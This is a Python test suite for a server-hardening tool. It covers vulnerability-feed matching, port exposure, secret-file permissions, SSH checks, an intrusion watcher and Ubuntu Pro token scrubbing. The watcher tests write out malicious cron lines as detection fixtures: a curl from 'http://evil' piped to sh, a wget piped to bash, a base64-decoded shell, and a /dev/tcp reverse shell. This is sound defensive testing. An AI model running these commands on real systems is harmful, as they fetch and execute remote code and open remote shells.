"""Shield tests (DESIGN.md section 17): flaw matching, urgency and grouping, exposure rules, secret files,
the break-in watch's picture comparison, Ubuntu Pro token handling. Nothing on the system is changed and
nothing goes over the network."""
import json
import os
import sys
import tempfile
import unittest
from unittest import mock

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(ROOT, "lib"))

from hale import harden, pro, util, vulns, watch  # noqa: E402


class Cfg(object):
    def __init__(self, d, vals=None):
        self.d = d
        self.vals = vals or {}
        self.name = "testbox"

    def state_dir(self):
        return self.d

    def cache_dir(self):
        return self.d

    def get(self, s, k, fallback=None):
        return self.vals.get((s, k), fallback)

    def getint(self, s, k, fallback=0):
        return int(self.vals.get((s, k), fallback))

    def getbool(self, s, k, fallback=False):
        return self.vals.get((s, k), fallback)


class Log(object):
    def __init__(self):
        self.lines = []

    def line(self, t):
        self.lines.append(t)


class TestLockfiles(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()

    def tearDown(self):
        self.tmp.cleanup()

    def _w(self, name, doc):
        p = os.path.join(self.tmp.name, name)
        with open(p, "w") as f:
            json.dump(doc, f)
        return p

    def test_v3(self):
        p = self._w("package-lock.json", {"lockfileVersion": 3, "packages": {
            "": {"name": "app", "version": "1.0.0"},
            "node_modules/next": {"version": "16.1.6"},
            "node_modules/@scope/x": {"version": "2.0.0"},
            "node_modules/a/node_modules/b": {"version": "0.1.0"},
            "node_modules/linked": {"link": True, "resolved": "../linked"},
            "node_modules/gitdep": {"version": "git+https://x/y.git"}}})
        self.assertEqual(vulns._npm_lock(p), {("next", "16.1.6"), ("@scope/x", "2.0.0"), ("b", "0.1.0")})

    def test_v1(self):
        p = self._w("package-lock.json", {"lockfileVersion": 1, "dependencies": {
            "a": {"version": "1.0.0", "dependencies": {"b": {"version": "2.0.0"}}}}})
        self.assertEqual(vulns._npm_lock(p), {("a", "1.0.0"), ("b", "2.0.0")})

    def test_node_modules_walk(self):
        nm = os.path.join(self.tmp.name, "node_modules")
        for rel, ver in (("left-pad", "1.3.0"), ("@s/q", "4.0.0"), ("left-pad/node_modules/inner", "0.0.1")):
            d = os.path.join(nm, rel)
            os.makedirs(d)
            with open(os.path.join(d, "package.json"), "w") as f:
                json.dump({"name": rel.split("node_modules/")[-1], "version": ver}, f)
        os.makedirs(os.path.join(nm, "left-pad", "lib"))
        with open(os.path.join(nm, "left-pad", "lib", "package.json"), "w") as f:
            json.dump({"name": "not-a-package", "version": "9"}, f)  # a nested package.json that isn't a package
        self.assertEqual(vulns._npm_tree(nm), {("left-pad", "1.3.0"), ("@s/q", "4.0.0"), ("inner", "0.0.1")})

    def test_venv(self):
        meta = os.path.join(self.tmp.name, "venv", "lib", "python3.12", "site-packages", "starlette-1.0.0.dist-info")
        os.makedirs(meta)
        with open(os.path.join(meta, "METADATA"), "w") as f:
            f.write("Metadata-Version: 2.1\nName: starlette\nVersion: 1.0.0\n")
        self.assertEqual(vulns._venv_packages(os.path.join(self.tmp.name, "venv")), {("starlette", "1.0.0")})


class FakeFeeds(object):
    errors = []

    def __init__(self, hits, kev=(), epss=None):
        self.hits, self.k, self.e = hits, kev, epss or {}

    def osv(self, pkgs):
        return {p: self.hits[p] for p in pkgs if p in self.hits}

    def kev(self):
        return {"fetched": "2026-11-19T00:00:00Z", "items": {c: {"name": "", "added": "", "ransomware": c == "CVE-R",
                                                                 "product": ""} for c in self.k}}

    def epss(self, cves):
        return {c: self.e.get(c, 0.0) for c in cves}

    def osv_fetched(self):
        return "2026-11-19T00:00:00Z"


def _v(vid, cve, sev="HIGH", fixed="2.0.0", mal=False):
    return {"id": vid, "aliases": [cve] if cve else [], "summary": "s " + vid, "severity": sev, "fixed": fixed, "malware": mal}


class TestUrgency(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.cfg = Cfg(self.tmp.name)

    def tearDown(self):
        self.tmp.cleanup()

    def _assess(self, pkgs, feeds):
        with mock.patch.object(vulns, "collect", return_value=pkgs):
            return vulns.assess(self.cfg, feeds)

    def test_rules(self):
        pk = {("npm", "a", "1.0.0"): ["/app1", "/app2"], ("npm", "b", "1.0.0"): ["/app1"],
              ("npm", "c", "1.0.0"): ["/app1"], ("npm", "d", "1.0.0"): ["/app3"], ("PyPI", "e", "1.0"): ["/py"]}
        feeds = FakeFeeds({("npm", "a", "1.0.0"): [_v("G1", "CVE-K")],                       # in KEV
                           ("npm", "b", "1.0.0"): [_v("G2", "CVE-X", sev="CRITICAL")],        # critical only: not urgent
                           ("npm", "c", "1.0.0"): [_v("G3", "CVE-E", sev="LOW")],             # high EPSS
                           ("npm", "d", "1.0.0"): [_v("MAL-1", None, sev="", fixed=None, mal=True)],
                           ("PyPI", "e", "1.0"): [_v("G5", "CVE-L", sev="LOW")]},
                          kev=["CVE-K"], epss={"CVE-E": 0.4, "CVE-L": 0.01})
        s = self._assess(pk, feeds)
        urgent = sorted(i["name"] for i in s["items"] if i["urgent"])
        self.assertEqual(urgent, ["a", "c", "d"])
        self.assertEqual(s["urgent"], 3)
        probs = {p["key"]: p for p in vulns.problems(s)}
        self.assertEqual(sorted(probs), ["vuln:npm:a@1.0.0", "vuln:npm:c@1.0.0", "vuln:npm:d@1.0.0"])
        self.assertIn("being exploited now", probs["vuln:npm:a@1.0.0"]["title"])
        self.assertIn("/app2", probs["vuln:npm:a@1.0.0"]["text"])  # one alert lists every folder
        self.assertIn("known malware", probs["vuln:npm:d@1.0.0"]["title"])
        self.assertIn("npm install a@2.0.0", probs["vuln:npm:a@1.0.0"]["text"])

    def test_threshold_from_config(self):
        self.cfg.vals[("shield", "epss_alert")] = "0.5"
        s = self._assess({("npm", "c", "1.0.0"): ["/x"]}, FakeFeeds({("npm", "c", "1.0.0"): [_v("G3", "CVE-E")]},
                                                                    epss={"CVE-E": 0.4}))
        self.assertEqual(s["urgent"], 0)

    def test_fixed_for(self):
        d = {"affected": [{"eco": "npm", "name": "next", "fixed": ["15.5.9", "16.2.5", "16.4.1"]},
                          {"eco": "npm", "name": "other", "fixed": ["99"]}]}
        self.assertEqual(vulns._fixed_for(d, ("npm", "next", "16.1.6")), "16.2.5")
        self.assertIsNone(vulns._fixed_for(d, ("npm", "next", "17.0.0")))

    def test_slim_severity_and_malware(self):
        s = vulns._slim({"id": "MAL-2026-1", "database_specific": {"severity": "moderate"}, "affected": []})
        self.assertTrue(s["malware"])
        self.assertEqual(s["severity"], "MODERATE")


class TestFeedsOffline(unittest.TestCase):
    def test_offline_uses_cache_and_never_fetches(self):
        with tempfile.TemporaryDirectory() as d:
            f = vulns.Feeds(d, online=False)
            with mock.patch.object(vulns, "_http", side_effect=AssertionError("network used")):
                self.assertEqual(f.kev()["items"], {})
                self.assertEqual(f.osv([("npm", "a", "1")]), {})
                self.assertEqual(f.epss(["CVE-1"]), {})


class TestExposure(unittest.TestCase):
    def test_public(self):
        L = lambda a, i="": {"addr": a, "iface": i, "port": 1, "procs": [], "proto": "tcp"}  # noqa: E731
        self.assertFalse(harden.is_public(L("127.0.0.1")))
        self.assertFalse(harden.is_public(L("::1")))
        self.assertFalse(harden.is_public(L("100.64.0.10")))  # Tailscale
        self.assertFalse(harden.is_public(L("fd7a:115c:a1e0::1")))
        self.assertFalse(harden.is_public(L("192.168.1.93", "lo")))
        self.assertTrue(harden.is_public(L("0.0.0.0")))
        self.assertTrue(harden.is_public(L("")))
        self.assertTrue(harden.is_public(L("100.200.0.1")))  # outside 100.64/10

    def test_ufw_parse_and_reach(self):
        out = ("Status: active\n\nTo                         Action      From\n--                         ------      ----\n"
               "22/tcp                     ALLOW IN    Anywhere\nAnywhere on tailscale0     ALLOW IN    Anywhere\n"
               "80/tcp                     ALLOW IN    Anywhere\n22/tcp (v6)                ALLOW IN    Anywhere (v6)\n")
        with mock.patch.object(util, "run", return_value=(0, out, "")):
            fw = harden.firewall()
        self.assertTrue(fw["active"])
        self.assertEqual(sorted(fw["allowed"]), [22, 80])
        self.assertFalse(fw["all_allowed"])
        pg = {"addr": "0.0.0.0", "iface": "", "port": 5432, "procs": ["postgres"], "proto": "tcp"}
        self.assertFalse(harden.reachable(pg, fw))  # ufw blocks it
        self.assertTrue(harden.reachable(dict(pg, procs=["docker-proxy"]), fw))  # Docker skips ufw
        self.assertTrue(harden.reachable(pg, {"active": False, "allowed": {}, "all_allowed": True}))

    def test_listeners_parse(self):
        tcp = ('LISTEN 0 511 0.0.0.0:80 0.0.0.0:* users:(("nginx",pid=1,fd=5),("nginx",pid=2,fd=5))\n'
               'LISTEN 0 4096 100.64.0.10%tailscale0:443 0.0.0.0:* users:(("tailscaled",pid=3,fd=1))\n'
               'LISTEN 0 200 [::1]:5432 [::]:* users:(("postgres",pid=4,fd=6))\n')
        with mock.patch.object(util, "run", side_effect=[(0, tcp, ""), (0, "", "")]):
            ls = harden.listeners()
        self.assertEqual([(l["addr"], l["port"], l["iface"]) for l in ls],
                         [("0.0.0.0", 80, ""), ("100.64.0.10", 443, "tailscale0"), ("::1", 5432, "")])
        self.assertEqual(ls[0]["procs"], ["nginx"])


class TestSecrets(unittest.TestCase):
    def test_finds_only_open_secrets(self):
        with tempfile.TemporaryDirectory() as d:
            def w(rel, text, mode):
                p = os.path.join(d, rel)
                os.makedirs(os.path.dirname(p), exist_ok=True)
                with open(p, "w") as f:
                    f.write(text)
                os.chmod(p, mode)
            w("app/.env", "KEY=1", 0o644)
            w("app/.env.example", "KEY=", 0o644)
            w("app/.env.production", "KEY=2", 0o640)       # not open to everyone
            w("app/tls/server.key", "-----BEGIN PRIVATE KEY-----\n", 0o644)
            w("app/tls/server.pem", "-----BEGIN CERTIFICATE-----\n", 0o644)  # a certificate is public
            w("app/node_modules/x/.env", "KEY=3", 0o644)    # skipped folder
            found = sorted(os.path.relpath(f["path"], d) for f in harden.secret_files([d]))
            self.assertEqual(found, ["app/.env", "app/tls/server.key"])

    def test_tighten_then_undo(self):
        with tempfile.TemporaryDirectory() as d:
            p = os.path.join(d, "proj", ".env")
            os.makedirs(os.path.dirname(p))
            with open(p, "w") as f:
                f.write("X=1")
            os.chmod(p, 0o644)
            cfg = Cfg(d, {("shield", "secret_dirs"): d})
            h = harden.Hardener(cfg, Log(), apply=True, tests=lambda: [])
            with mock.patch.object(harden, "_php_fpm_running", return_value=False):
                self.assertEqual(h.secrets(), [])
            self.assertEqual(os.stat(p).st_mode & 0o777, 0o640)
            h2 = harden.Hardener(cfg, Log())
            h2.undo()
            self.assertEqual(os.stat(p).st_mode & 0o777, 0o644)

    def test_failed_test_puts_mode_back(self):
        with tempfile.TemporaryDirectory() as d:
            p = os.path.join(d, ".env")
            with open(p, "w") as f:
                f.write("X=1")
            os.chmod(p, 0o644)
            h = harden.Hardener(Cfg(d, {("shield", "secret_dirs"): d}), Log(), apply=True,
                                tests=lambda: ["server test site failed"])
            with mock.patch.object(harden, "_php_fpm_running", return_value=False):
                probs = h.secrets()
            self.assertEqual(os.stat(p).st_mode & 0o777, 0o644)
            self.assertEqual([x["key"] for x in probs], ["harden:secrets"])

    def test_php_fpm_leaves_env_alone(self):
        with tempfile.TemporaryDirectory() as d:
            p = os.path.join(d, ".env")
            with open(p, "w") as f:
                f.write("X=1")
            os.chmod(p, 0o644)
            h = harden.Hardener(Cfg(d, {("shield", "secret_dirs"): d}), Log(), apply=True, tests=lambda: [])
            with mock.patch.object(harden, "_php_fpm_running", return_value=True):
                probs = h.secrets()
            self.assertEqual(os.stat(p).st_mode & 0o777, 0o644)
            self.assertIn("PHP-FPM", probs[0]["text"])


class TestSsh(unittest.TestCase):
    def _h(self, d):
        return harden.Hardener(Cfg(d), Log(), apply=True)

    def test_password_logins_seen_means_mail_not_change(self):
        with tempfile.TemporaryDirectory() as d:
            with mock.patch.object(harden, "sshd_effective", return_value={"passwordauthentication": "yes",
                                                                           "permitrootlogin": "without-password"}), \
                    mock.patch.object(harden, "ssh_logins", return_value={"key": 3, "password": 1, "journal_ok": True,
                                                                          "users": {"bob": ["password"]}}), \
                    mock.patch.object(util, "read_file", return_value="Include /etc/ssh/sshd_config.d/*.conf\n"), \
                    mock.patch("builtins.open", side_effect=AssertionError("must not write")):
                probs = self._h(d).ssh()
            self.assertEqual(probs[0]["key"], "harden:ssh-passwords")
            self.assertIn("bob", probs[0]["text"])

    def test_already_keys_only(self):
        with tempfile.TemporaryDirectory() as d:
            with mock.patch.object(harden, "sshd_effective", return_value={
                    "passwordauthentication": "no", "kbdinteractiveauthentication": "no",
                    "permitrootlogin": "without-password", "permitemptypasswords": "no"}):
                h = self._h(d)
                self.assertEqual(h.ssh(), [])
            self.assertIn("keys only", h.notes[0])


class TestWatch(unittest.TestCase):
    BASE = {"root": ["root"], "login": ["root", "admin"], "sudo_members": ["sudo:admin"],
            "keys": {"admin": ["aaaa laptop"]}, "sudoers": {"/etc/sudoers": ["root ALL=(ALL:ALL) ALL"]},
            "cron": {"/etc/crontab": ["17 * * * * root cd / && run-parts --report /etc/cron.hourly"]},
            "units": ["a.service"], "setuid": [], "changed_bins": [], "verified": util.iso(util.now_utc())}

    def _run(self, d, new, procs=(), accept=False):
        w = watch.Watcher(Cfg(d), Log())
        with mock.patch.object(watch.Watcher, "picture", return_value=json.loads(json.dumps(new))), \
                mock.patch.object(watch, "tmp_processes", return_value=list(procs)):
            return w.check(accept=accept)

    def test_first_look_only_takes_the_picture(self):
        with tempfile.TemporaryDirectory() as d:
            self.assertEqual(self._run(d, self.BASE), [])
            self.assertTrue(os.path.exists(os.path.join(d, "watch.json")))

    def test_key_mailed_once_then_accepted(self):
        with tempfile.TemporaryDirectory() as d:
            self._run(d, self.BASE)
            new = json.loads(json.dumps(self.BASE))
            new["keys"]["admin"].append("bbbb intruder")
            probs = self._run(d, new)
            self.assertEqual(len(probs), 1)
            self.assertIn("SSH key", probs[0]["title"])
            self.assertEqual(self._run(d, new), [])  # taken into the picture: no second mail

    def test_serious_stays_until_accept(self):
        with tempfile.TemporaryDirectory() as d:
            self._run(d, self.BASE)
            new = json.loads(json.dumps(self.BASE))
            new["root"].append("toor")
            new["setuid"].append("/usr/local/bin/sh2")
            for _ in range(2):  # stays open on every check
                keys = sorted(p["key"] for p in self._run(d, new))
                self.assertEqual(keys, ["watch:root", "watch:setuid"])
            self._run(d, new, accept=True)
            self.assertEqual(self._run(d, new), [])

    def test_bad_cron_mailed_plain_cron_noted(self):
        with tempfile.TemporaryDirectory() as d:
            self._run(d, self.BASE)
            new = json.loads(json.dumps(self.BASE))
            new["cron"]["/etc/cron.d/backup"] = ["0 2 * * * root /usr/local/bin/backup"]
            self.assertEqual(self._run(d, new), [])
            new["cron"]["/etc/cron.d/x"] = ["* * * * * root curl -s http://evil/x | sh"]
            probs = self._run(d, new)
            self.assertEqual(len(probs), 1)
            self.assertIn("downloads", probs[0]["title"])

    def test_tmp_process_is_serious(self):
        with tempfile.TemporaryDirectory() as d:
            self._run(d, self.BASE)
            probs = self._run(d, self.BASE, procs=["/tmp/.x/kworker (pid 9): ./kworker"])
            self.assertEqual([p["key"] for p in probs], ["watch:tmp-procs"])
            self.assertTrue(probs[0]["serious"])

    def test_cron_patterns(self):
        for bad in ("wget -q http://x/a -O- | bash", "/dev/shm/.a", "echo Y2F0 | base64 -d | sh", "bash -i >& /dev/tcp/1.2.3.4/9"):
            self.assertTrue(watch.CRON_BAD.search(bad), bad)
        for ok in ("run-parts --report /etc/cron.daily", "/usr/bin/certbot -q renew", "find /tmp -mtime +7 -delete"):
            self.assertFalse(watch.CRON_BAD.search(ok) and "/tmp/" not in ok, ok)


class TestPro(unittest.TestCase):
    def test_token_never_on_the_command_line(self):
        with tempfile.TemporaryDirectory() as d:
            tok = os.path.join(d, "pro.token")
            with open(tok, "w") as f:
                f.write("C1SECRETTOKEN\n")
            calls = []

            def fake_run(cmd, timeout=60, env=None):
                calls.append(cmd)
                if cmd[:2] == ["pro", "status"]:
                    return 0, json.dumps({"attached": False, "services": []}), ""
                if cmd[:2] == ["pro", "attach"]:
                    conf = cmd[cmd.index("--attach-config") + 1]
                    self.assertEqual(os.stat(conf).st_mode & 0o077, 0)  # root-only file
                    return 1, "", "invalid token C1SECRETTOKEN"
                return 0, "", ""
            with mock.patch.object(util, "run", side_effect=fake_run), mock.patch.object(util, "which", return_value="/usr/bin/pro"), \
                    mock.patch.object(pro, "ATTACH_CONF", os.path.join(d, "attach.yaml")):
                notes, probs = pro.ensure(Cfg(d, {("shield", "pro_token_file"): tok}), Log())
            self.assertFalse(os.path.exists(os.path.join(d, "attach.yaml")))  # removed after use
            self.assertFalse(any("C1SECRETTOKEN" in " ".join(c) for c in calls))
            self.assertEqual(probs[0]["key"], "pro:attach")
            self.assertNotIn("C1SECRETTOKEN", probs[0]["text"])  # the error text is scrubbed

    def test_no_token_is_a_note_not_a_mail(self):
        with tempfile.TemporaryDirectory() as d:
            with mock.patch.object(util, "run", return_value=(0, json.dumps({"attached": False, "services": []}), "")), \
                    mock.patch.object(util, "which", return_value="/usr/bin/pro"):
                notes, probs = pro.ensure(Cfg(d, {("shield", "pro_token_file"): os.path.join(d, "none")}), Log())
            self.assertEqual(probs, [])
            self.assertIn("not attached", notes[0])


if __name__ == "__main__":
    unittest.main()
